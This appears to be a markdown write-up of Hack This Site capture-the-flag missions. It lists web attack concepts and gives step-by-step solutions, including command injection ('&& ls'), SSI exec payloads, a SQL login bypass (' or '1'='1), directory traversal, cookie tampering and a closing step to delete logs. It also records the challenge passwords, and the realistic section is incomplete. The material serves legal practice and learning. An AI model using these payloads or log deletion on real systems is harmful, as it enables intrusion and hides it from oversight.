# Concepts

## Concepts for Hack This Site Missions


**Buffer Overflow**

	•	Realistic Mission 15


**Command Injection**

	•	Basic Mission 7
	•	Basic Mission 8
	•	Basic Mission 9
	•	Realistic Mission 11


**Cookie Stealing**

	•	Realistic Mission 9


**Cookie Tampering**

	•	Basic Mission 10
	•	Realistic Mission 8
	•	Realistic Mission 9
	•	Realistic Mission 10


**Cross-Site Scripting**

	•	Realistic Mission 9


**Directory Traversal**

	•	Basic Mission 9
	•	Basic Mission 11
	•	Realistic Mission 3
	•	Realistic Mission 7
	•	Realistic Mission 11
	•	Realistic Mission 12
	•	Realistic Mission 13
	•	Realistic Mission 15


**Decryption**

	•	Basic Mission 6
	•	Realistic Mission 6


**Hash Cracking**

	•	Realistic Mission 5
	•	Realistic Mission 7
	•	Realistic Mission 13
	•	Realistic Mission 15


**HTML Tampering**

	•	Basic Mission 4
	•	Basic Mission 5
	•	Realistic Mission 1


**JavaScript Injection**

	•	Realistic Mission 8
	•	Realistic Mission 10
	•	Realistic Mission 15

**JavaScript Tampering**

	•	JavaScript Missions 1-7


**Local File Intrusion**

	•	Basic Mission 3
	•	Realistic Mission 12
	•	Realistic Mission 14
	•	Privilege Escalation
	•	Realistic Mission 11


**SQL Injection**

	•	Dumping Tables
	•	Realistic Mission 8
	•	Login Bypassing
	•	Realistic Mission 2
	•	Null Byte Injection
	•	Realistic Mission 14


**UNION Attack**

	•	Realistic Mission 4


**Plaintext Attack**

	•	Realistic Mission 15


**User Agent Tampering**

	•	Realistic Mission 10


**URL Tampering**

	•	Realistic Mission 1
	•	Realistic Mission 10


1. **Command injection**: Exploiting a vulnerability to execute arbitrary commands on a system.  
   Example: Modifying a website's search functionality to execute system commands.

2. **Directory traversal**: Accessing files or directories outside of the web server's root directory.  
   Example: Changing a URL parameter to navigate to sensitive system files.

3. **Privilege escalation**: Elevating user privileges to gain unauthorized access.  
   Example: Exploiting a flaw to upgrade from a regular user to an administrator.

4. **Hidden links**: Links embedded in a webpage's source code but not visible on the page.  
   Example: Embedding links to malicious sites disguised as legitimate ones.

5. **Understanding account permissions**: Understanding and exploiting the level of access granted to a user account.  
   Example: Exploiting a misconfigured account to access sensitive data.

6. **Exploiting weak passwords**: Gaining unauthorized access by exploiting passwords that are easy to guess or crack.  
   Example: Using a dictionary attack to guess a user's password.

7. **Changing the user agent**: Modifying the user agent string sent to the server to impersonate a different client.  
   Example: Changing the user agent to access restricted content meant for specific browsers.

8. **Cookie tampering**: Modifying cookies to gain unauthorized access or manipulate session data.  
   Example: Altering a session cookie to impersonate another user.

9. **JavaScript injection**: Injecting malicious JavaScript code into a webpage.  
   Example: Injecting code to steal user credentials entered on a login page.

10. **URL tampering**: Modifying parameters or components of a URL to exploit vulnerabilities.  
    Example: Changing parameters to access restricted areas of a website.

11. **SQL injection**: Exploiting SQL vulnerabilities to manipulate a database.  
    Example: Injecting SQL code into a login form to bypass authentication.

12. **Cross-site scripting (XSS)**: Injecting malicious scripts into web pages viewed by other users.  
    Example: Injecting code to steal session cookies from other users.

13. **Encryption and decryption**: Encoding and decoding data to protect it from unauthorized access.  
    Example: Encrypting sensitive information before storing it in a database.

14. **Hash cracking**: Decrypting hashed passwords to reveal the original plaintext.  
    Example: Using brute force or dictionary attacks to crack hashed passwords.

15. **HTML manipulation**: Altering the structure or content of HTML documents.  
    Example: Modifying HTML code to inject malicious scripts.

16. **robots.txt**: A file that instructs web crawlers which pages to crawl or ignore.  
    Example: Using robots.txt to hide sensitive directories from search engines.

17. **UNIX commands, ls**: Listing files and directories in a UNIX-based operating system.  
    Example: Using the `ls` command to view the contents of a directory.

18. **SSI injection**: Exploiting server-side includes to execute arbitrary code.  
    Example: Injecting code into a webpage to include content from an external source.

19. **URI schemes**: Identifiers used to specify resources or actions on the internet.  
    Example: Using the `mailto:` URI scheme to open the default email client.

20. **Local file intrusion**: Accessing files stored on the local file system.  
    Example: Exploiting a vulnerability to read sensitive files on the server.

21. **Plaintext attack**: Revealing sensitive information stored in plaintext format.  
    Example: Accessing a configuration file containing passwords stored in plaintext.

22. **Buffer overflow**: Exploiting a flaw to overwrite memory beyond the boundaries of a buffer.  
    Example: Injecting excessive data into a buffer to execute arbitrary code.

23. **Cross-Site Request Forgery (CSRF)**: Exploiting the trust a website has in a user's browser to perform unauthorized actions on behalf of the user.
   - Example: Forging a request to transfer funds from a user's bank account without their knowledge.

24. **Session hijacking**: Taking over an active session between a user and a web application to gain unauthorized access.
   - Example: Stealing a session cookie to impersonate a logged-in user and perform actions on their behalf.

25. **Clickjacking**: Tricking users into clicking on a disguised UI element to perform unintended actions without their knowledge.
   - Example: Overlaying a transparent page element over a legitimate button, so clicking the button actually performs a different action.

26. **Denial of Service (DoS) and Distributed Denial of Service (DDoS)**: Overloading a server or network with excessive traffic to disrupt normal operations.
   - Example: Flooding a website with requests to make it unreachable to legitimate users.

27. **Cross-Origin Resource Sharing (CORS) misconfiguration**: Allowing unauthorized websites to access restricted resources on a web server.
   - Example: Allowing a malicious website to make AJAX requests to a vulnerable web application and retrieve sensitive data.

28. **XML External Entity (XXE) Injection**: Exploiting vulnerable XML parsers to disclose confidential data or execute arbitrary code.
   - Example: Injecting an external entity into an XML document to read sensitive files on the server.

 

## Basic Missions

1. **Basic HTML**

Basic Level 1

view source

<img width="1209" alt="hackthissite basic level 1" src="https://github.com/taylorjohn/hacking/assets/13502439/50116736-e3ab-4b49-ac51-820cc1051b61">

2. **Basic HTML**

Basic Level 2

Network Security Sam set up a password protection script. He made it load the real password from an unencrypted text file and compare it to the password the user enters. However, he neglected to upload the password file...

Dude never upload password file so **just hit submit with blank field**. If you put in a password it will fail. I doubt this will be the case in real life but never hurts to try all possible avenues.

3. **Basic HTML**

Basic Level 3

This time Network Security Sam remembered to upload the password file, but there were deeper problems than that.

view source 

`<input type="hidden" name="file" value="password.php" />`

goto 

https://www.hackthissite.org/missions/basic/3/password.php

view source 

`<body>2694e834</body>`

the password is '2694e834'

4. **HTML Tampering**

`<input type="hidden" name="to" value="sam@hackthissite.org" />`

Change email "sam@hackthissite.org" to one you have access to (a throwaway one in practice) and the form will mail you the password to your@email.com.

**(Note: If this is not the email address on your HackThisSite profile, no email will actually be sent.)**


<img width="631" alt="Screenshot 2024-02-10 at 12 53 04 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/3ae9e082-5d70-49c7-8064-8b5307138540">




5. **HTML Tampering**

<input type="hidden" name="to" value="sam@hackthissite.org" />

Change email "[sam@hackthissite.org](mailto:sam@hackthissite.org)" to one you have access to (a throwaway one in practice) and the form will mail you the password to [your@email.com](mailto:your@email.com).

Password reminder successfully sent to your@email.com


**(Note: If this is not the email address on your HackThisSite profile, no email will actually be sent.)**


<img width="803" alt="Screenshot 2024-02-10 at 12 48 59 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/e1385206-12c0-4e8a-ac16-08f5f3f152b9">


6.


Network Security Sam has encrypted his password. The encryption system is publically available and can be accessed with this form:

Please enter a string to have it encrypted.

[         ] [ Encrypt ]

You have recovered his encrypted password. It is:

`41;8hh8>`

Decrypt the password and enter it below to advance to the next level.

Password:

[         ] [ Decrypt ]

so enter so characters like 'aaaaa' becomes

Your encrypted string is: 'abcde'

ok lets analyze this for a pattern.

so a +0 then a+1, then a+2 then a+3 you see where this going a+4

so to decrypt or reverse the ascii value we need to do the reverse a-0, then b-1 then c-2, then d-3 and finally e-4

and we get back to 'aaaaa'

I made a quick python file to solve this

<img width="973" alt="Screenshot 2024-02-10 at 1 13 21 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/3fcc65af-d7f8-4f0f-b1c4-a7f671c99233">



`Decrypted: 4095dc27`


7. **Command Injection**

Basic Mission 7

This time Network Security sam has saved the unencrypted level7 password in an obscurely named file saved in this very directory.

In other unrelated news, Sam has set up a script that returns the output from the UNIX cal command. Here is the script:

Enter the year you wish to view and hit 'view'.
  


Password:


goto
https://www.hackthissite.org/missions/basic/7/cal.pl


`&& ls`


<img width="686" alt="Screenshot 2024-02-10 at 1 30 25 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/699f2b18-d3dc-4398-8336-fbc84dd5ff48">

there its is hanging out in there

`k1kh31b1n55h.php`


8. **Server Side Includes (SSI). **

Injection of following code to the input text field in the form :

`<!--#exec cmd="ls" --> l`

we in the tmp dir so we need to back out to the correct one.

`<!--#exec cmd="ls ../" -->`


<img width="1079" alt="Screenshot 2024-02-10 at 1 35 14 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/431dfe8b-dda9-4574-ae39-4ab7888b9fd3">

`au12ha39vc.php` so goto

https://www.hackthissite.org/missions/basic/8/au12ha39vc.php


<img width="815" alt="Screenshot 2024-02-10 at 1 38 59 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/b907141e-1b67-4c3b-8017-e2123a11f980">

and you get the password '4676ffe4'



9.

Same vulnerability can be used from previous mission however you will need to go back to mission 8 and navigate into mission 9


`<!--#exec cmd="ls ../../9/" -->`

<img width="815" alt="Screenshot 2024-02-10 at 1 48 54 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/f6847525-d735-4ae4-8140-4fb1f64c3538">

navigate to that url in the correct /9/ not the temp or level 8.

`p91e283zc3.php` 

`https://www.hackthissite.org/missions/basic/9/p91e283zc3.php`

and you will see the password.

<img width="815" alt="Screenshot 2024-02-10 at 1 53 19 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/40285866-0f2e-48c2-ae5f-ab821d16ca68">


`5ae99402`

boom!!

10.


edit cookie from No to Yes


<img width="864" alt="Screenshot 2024-02-10 at 1 58 19 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/e6cb33d7-c6f4-4009-90f2-58bb673989bc">


save cooke and submit.

you can also do this by intercepting and forwarding the cookie. will add this method later.


11.


All Elton John Songs

Eventually https://www.hackthissite.org/missions/basic/11/e/ works. 
Click through the ensuing directories you discover and you'll end up at https://www.hackthissite.org/missions/basic/11/e/l/t/o/n/. 
his directory seems empty, but try accessing the .htaccess file at https://www.hackthissite.org/missions/basic/11/e/l/t/o/n/.htaccess.

knowledge of the .htaccess file comes in handy here. used to block google and other bots from crawling and indexing files on your site.

    `IndexIgnore DaAnswer.* .htaccess

    <Files .htaccess>

    require all granted

    </Files>`

goto https://www.hackthissite.org/missions/basic/11/e/l/t/o/n/DaAnswer/

<img width="815" alt="Screenshot 2024-02-10 at 2 10 19 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/22f0fee9-1ac3-4999-8628-ef6304b64892">

says

`The answer is available! Just look a little harder.`



which is a stupid riddle for the password being 'available'


got https://www.hackthissite.org/missions/basic/11/index.php

to enter it


boom Basic is completed

## Realistic Missions

1. **Mission 1**


From: HeavyMetalRyan

Message: Hey man, I need a big favour from you. Remember that website I showed you once before? [Uncle Arnold's Band Review Page](https://www.hackthissite.org/missions/realistic/1/)? 

Well, a long time ago I made a $500 bet with a friend that my band would be at the top of the list by the end of the year. Well, as you already know, two of my band members have died in a horrendous car accident... but this ass hole still insists that the bet is on!

I know you're good with computers and stuff, so I was wondering, is there any way for you to hack this website and make my band on the top of the list? My band is Raging Inferno. Thanks a lot, man!


view source


2. **Mission 2**

From: DestroyFascism

Message: I have been informed that you have quite admirable hacking skills. Well, this racist hate group is using [their website](https://www.hackthissite.org/missions/realistic/2) to organize a mass gathering of ignorant racist bastards. We cannot allow such bigoted aggression to happen. If you can gain access to their administrator page and post messages to their main page, we would be eternally grateful.

view source

`<a href="/missions/realistic/2/update.php"><font color="#000000">update</font></a>`

https://www.hackthissite.org/missions/realistic/2/update.php

user and password login present here

<img width="1311" alt="Screenshot 2024-02-13 at 11 39 29 AM" src="https://github.com/taylorjohn/hacking/assets/13502439/03e35443-0eca-46e5-8142-13c30d70f8cc">

try ' should give sql error if it does then you can do infection to bypass

`' or '1'='1`

`user: ' or '1'='1`
`password:' or '1'='1`

enter to bypass them

3.


<!--Note to the webmasterThis website has been hacked, but not totally destroyed. The old website is still up. I simply copied the old index.html file to oldindex.html and remade this one. Sorry about the inconvenience.-->

https://www.hackthissite.org/missions/realistic/3/oldindex.html

view and copy source



https://www.hackthissite.org/missions/realistic/3/submitpoems.php

as the title of the poem

`../index.html`


paste the source-code as poem


4.



9. 

sign in using you friends credentials 

user: r-conner@crappysoft.com
password: Ilovemywork

and see the bosses name is m-crap (owner)

<img width="1045" alt="Screenshot 2024-02-10 at 2 49 42 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/d67bcd5b-7242-42a1-b834-482e6c6fa1da">


<img width="1275" alt="Screenshot 2024-02-10 at 3 02 05 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/71facede-56e1-472f-9176-ad0803ee33b5">


`strUsername=m-crap%40crappysoft.com; `
`strPassword=94a35a3b7befff5eb2a8415af04aa16c; intID=1;`

cookies


<img width="895" alt="Screenshot 2024-02-10 at 3 04 43 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/b9e0f19d-e5e1-44ee-92bf-58eb1640149b">


<img width="1275" alt="Screenshot 2024-02-10 at 3 07 27 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/ca8605ed-ab0c-401e-bcb5-d716b6df0a24">



<img width="1275" alt="Screenshot 2024-02-10 at 3 07 27 PM" src="https://github.com/taylorjohn/hacking/assets/13502439/38cd2d97-e502-4633-8a80-2169f9b7eb35">


he is paid but now delete the logs





